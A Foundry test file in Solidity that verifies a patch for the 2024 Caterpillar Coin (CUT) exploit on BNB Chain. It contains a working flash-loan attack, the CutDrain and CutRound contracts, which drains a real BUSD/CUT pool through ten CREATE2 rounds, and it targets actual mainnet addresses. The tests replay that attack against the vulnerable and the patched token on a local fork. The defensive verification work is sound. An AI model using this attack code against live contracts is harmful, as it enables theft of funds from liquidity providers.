// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Caterpillar Coin (CUT) exploit (BSC, Sep 2024).
//
// The fix (patch/fix.diff): in actDealLPRemoveBehavior() a "value-preserved" amount larger
// than the CUT the pool actually returned is capped (`leftAmount = amount`) instead of the
// surplus being added to the remover's `_balances`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Main.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-09-Caterpillar_Coin_CUT_exp -vv

IERC20 constant BUSD_T = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant CUT_T = IERC20(0x7057F3b0F4D0649B428F0D8378A8a0E7D21d36a7);
Uni_Router_V2 constant ROUTER_T = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
Uni_Pair_V2 constant WBNBUSDT2_T = Uni_Pair_V2(0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE);
Uni_Pair_V2 constant BUSDCUT_T = Uni_Pair_V2(0x83681F67069A154815a0c6C2C97e2dAca6eD3249);

/// The DeFiHackLabs attack from test/Caterpillar_Coin_CUT_exp.sol (testExploit + pancakeCall +
/// the CREATE2 helpers), moved into its own contract so it can run against both versions.
contract CutDrain {
    uint256 borrowAmount;

    function run() external {
        borrowAmount = 4_500_000 ether;
        WBNBUSDT2_T.swap(
            borrowAmount, 0, address(this), "0x0000000000000000000000000000000000000000000000000000000000000001"
        );
        BUSD_T.transfer(msg.sender, BUSD_T.balanceOf(address(this)));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        for (uint256 i = 0; i < 10; i++) {
            uint256 attBal = BUSD_T.balanceOf(address(BUSDCUT_T)) * 3;
            BUSD_T.transfer(calAddress(i), attBal);
            createContract(i);
        }
        // payback
        BUSD_T.transfer(msg.sender, ((borrowAmount / 9975) * 10_000) + 10_000);
    }

    function calAddress(uint256 salt) internal view returns (address) {
        bytes memory bytecode = type(CutRound).creationCode;
        bytes32 hash = keccak256(abi.encodePacked(bytes1(0xff), address(this), salt, keccak256(bytecode)));
        return address(uint160(uint256(hash)));
    }

    function createContract(uint256 salt) internal {
        bytes memory bytecode = type(CutRound).creationCode;
        assembly {
            pop(create2(0, add(bytecode, 0x20), mload(bytecode), salt))
        }
    }
}

/// One round, verbatim from the PoC's `Attack`: buy CUT, add liquidity, sell, remove liquidity, sell.
contract CutRound {
    constructor() {
        uint256 busdBal = BUSD_T.balanceOf(address(this));
        BUSD_T.approve(address(ROUTER_T), type(uint256).max);
        CUT_T.approve(address(ROUTER_T), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BUSD_T);
        path[1] = address(CUT_T);
        ROUTER_T.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            busdBal * 7 / 10, 0, path, address(this), block.timestamp + 1
        );
        uint256 busdBalNew = BUSD_T.balanceOf(address(this));
        uint256 cutBal = CUT_T.balanceOf(address(this));
        ROUTER_T.addLiquidity(
            address(BUSD_T), address(CUT_T), busdBalNew * 3 / 10, cutBal, 0, 0, address(this), block.timestamp + 1
        );
        uint256 cutBalNew = CUT_T.balanceOf(address(this));
        path[0] = address(CUT_T);
        path[1] = address(BUSD_T);
        ROUTER_T.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            cutBalNew, 0, path, address(this), block.timestamp + 1
        );
        BUSDCUT_T.transfer(address(BUSDCUT_T), BUSDCUT_T.balanceOf(address(this)));
        BUSDCUT_T.burn(address(this));
        cutBalNew = CUT_T.balanceOf(address(this));
        ROUTER_T.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            cutBalNew, 0, path, address(this), block.timestamp + 1
        );
        BUSD_T.transfer(msg.sender, BUSD_T.balanceOf(address(this)));
    }
}

contract CaterpillarCutPatchTest is Test {
    address constant CUT_ADDR = 0x7057F3b0F4D0649B428F0D8378A8a0E7D21d36a7;
    string constant PATCHED_RUNTIME = "patch/runtime/0x7057f3b0f4d0649b428f0d8378a8a0e7d21d36a7.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 42_131_697 - 1);
        vm.label(CUT_ADDR, "CUT");
        vm.label(address(BUSDCUT_T), "BUSD/CUT pair");
    }

    function _applyPatch() internal {
        vm.etch(CUT_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched token mints on LP removal and the pool is drained (same attack, same block).
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = BUSD_T.balanceOf(address(BUSDCUT_T));
        uint256 mineBefore = BUSD_T.balanceOf(address(this));
        CutDrain drain = new CutDrain();
        drain.run();
        uint256 profit = BUSD_T.balanceOf(address(this)) - mineBefore;
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSD before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool BUSD after", BUSD_T.balanceOf(address(BUSDCUT_T)), 18);
        assertGt(profit, 1_000_000 ether, "vulnerable CUT should be drained");
    }

    /// The patched token: the same attack cannot repay its flash loan, and the pool keeps its BUSD.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = BUSD_T.balanceOf(address(BUSDCUT_T));
        uint256 mineBefore = BUSD_T.balanceOf(address(this));
        CutDrain drain = new CutDrain();
        vm.expectRevert("BEP20: transfer amount exceeds balance");
        drain.run();
        emit log_named_decimal_uint("patched: attacker BUSD before", mineBefore, 18);
        emit log_named_decimal_uint("patched: attacker BUSD after", BUSD_T.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: pool BUSD after", BUSD_T.balanceOf(address(BUSDCUT_T)), 18);
        assertEq(BUSD_T.balanceOf(address(this)), mineBefore, "attacker must not profit");
        assertEq(BUSD_T.balanceOf(address(BUSDCUT_T)), poolBefore, "pool BUSD must be intact");
    }

    /// Without the flash-loan wrapper, a single patched round shows the cause directly: the LP
    /// removal no longer credits more CUT than the pool paid out, so the round loses BUSD.
    function test_patched_singleRoundLosesMoney() public {
        _applyPatch();
        uint256 seed = BUSD_T.balanceOf(address(BUSDCUT_T)) * 3;
        deal(address(BUSD_T), address(this), seed);
        address round = _roundAddress(0);
        BUSD_T.transfer(round, seed);
        _deployRound(0);
        uint256 back = BUSD_T.balanceOf(address(this));
        emit log_named_decimal_uint("patched: round seed BUSD", seed, 18);
        emit log_named_decimal_uint("patched: round BUSD back", back, 18);
        assertGt(round.code.length, 0, "round ran");
        assertLt(back, seed, "a patched round must not be profitable");
    }

    /// The patch keeps liquidity working: an honest add + remove returns the CUT the pool pays out,
    /// minus the 2% removal fee, and nothing more.
    function test_patched_removeLiquidityStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(BUSD_T), alice, 20_000 ether);
        vm.startPrank(alice, alice);
        BUSD_T.approve(address(ROUTER_T), type(uint256).max);
        CUT_T.approve(address(ROUTER_T), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BUSD_T);
        path[1] = address(CUT_T);
        ROUTER_T.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            10_000 ether, 0, path, alice, block.timestamp + 1
        );
        vm.warp(block.timestamp + 1 days);
        ROUTER_T.addLiquidity(
            address(BUSD_T), address(CUT_T), 10_000 ether, CUT_T.balanceOf(alice), 0, 0, alice, block.timestamp + 1
        );
        uint256 lp = BUSDCUT_T.balanceOf(alice);
        assertGt(lp, 0, "alice got LP");
        vm.warp(block.timestamp + 1 days);
        uint256 cutBefore = CUT_T.balanceOf(alice);
        uint256 busdBefore = BUSD_T.balanceOf(alice);
        uint256 poolCutBefore = CUT_T.balanceOf(address(BUSDCUT_T));
        BUSDCUT_T.transfer(address(BUSDCUT_T), lp);
        BUSDCUT_T.burn(alice);
        vm.stopPrank();
        uint256 cutGot = CUT_T.balanceOf(alice) - cutBefore;
        uint256 poolCutOut = poolCutBefore - CUT_T.balanceOf(address(BUSDCUT_T));
        emit log_named_decimal_uint("patched: CUT paid out by the pool", poolCutOut, 6);
        emit log_named_decimal_uint("patched: CUT credited to alice", cutGot, 6);
        emit log_named_decimal_uint("patched: BUSD returned", BUSD_T.balanceOf(alice) - busdBefore, 18);
        assertGt(BUSD_T.balanceOf(alice), busdBefore, "BUSD side returned");
        assertGt(cutGot, 0, "CUT side returned");
        assertLe(cutGot, poolCutOut, "no CUT beyond what the pool paid out");
    }

    function _roundAddress(uint256 salt) internal view returns (address) {
        bytes32 hash = keccak256(
            abi.encodePacked(bytes1(0xff), address(this), salt, keccak256(type(CutRound).creationCode))
        );
        return address(uint160(uint256(hash)));
    }

    function _deployRound(uint256 salt) internal {
        bytes memory bytecode = type(CutRound).creationCode;
        assembly {
            pop(create2(0, add(bytecode, 0x20), mload(bytecode), salt))
        }
    }
}
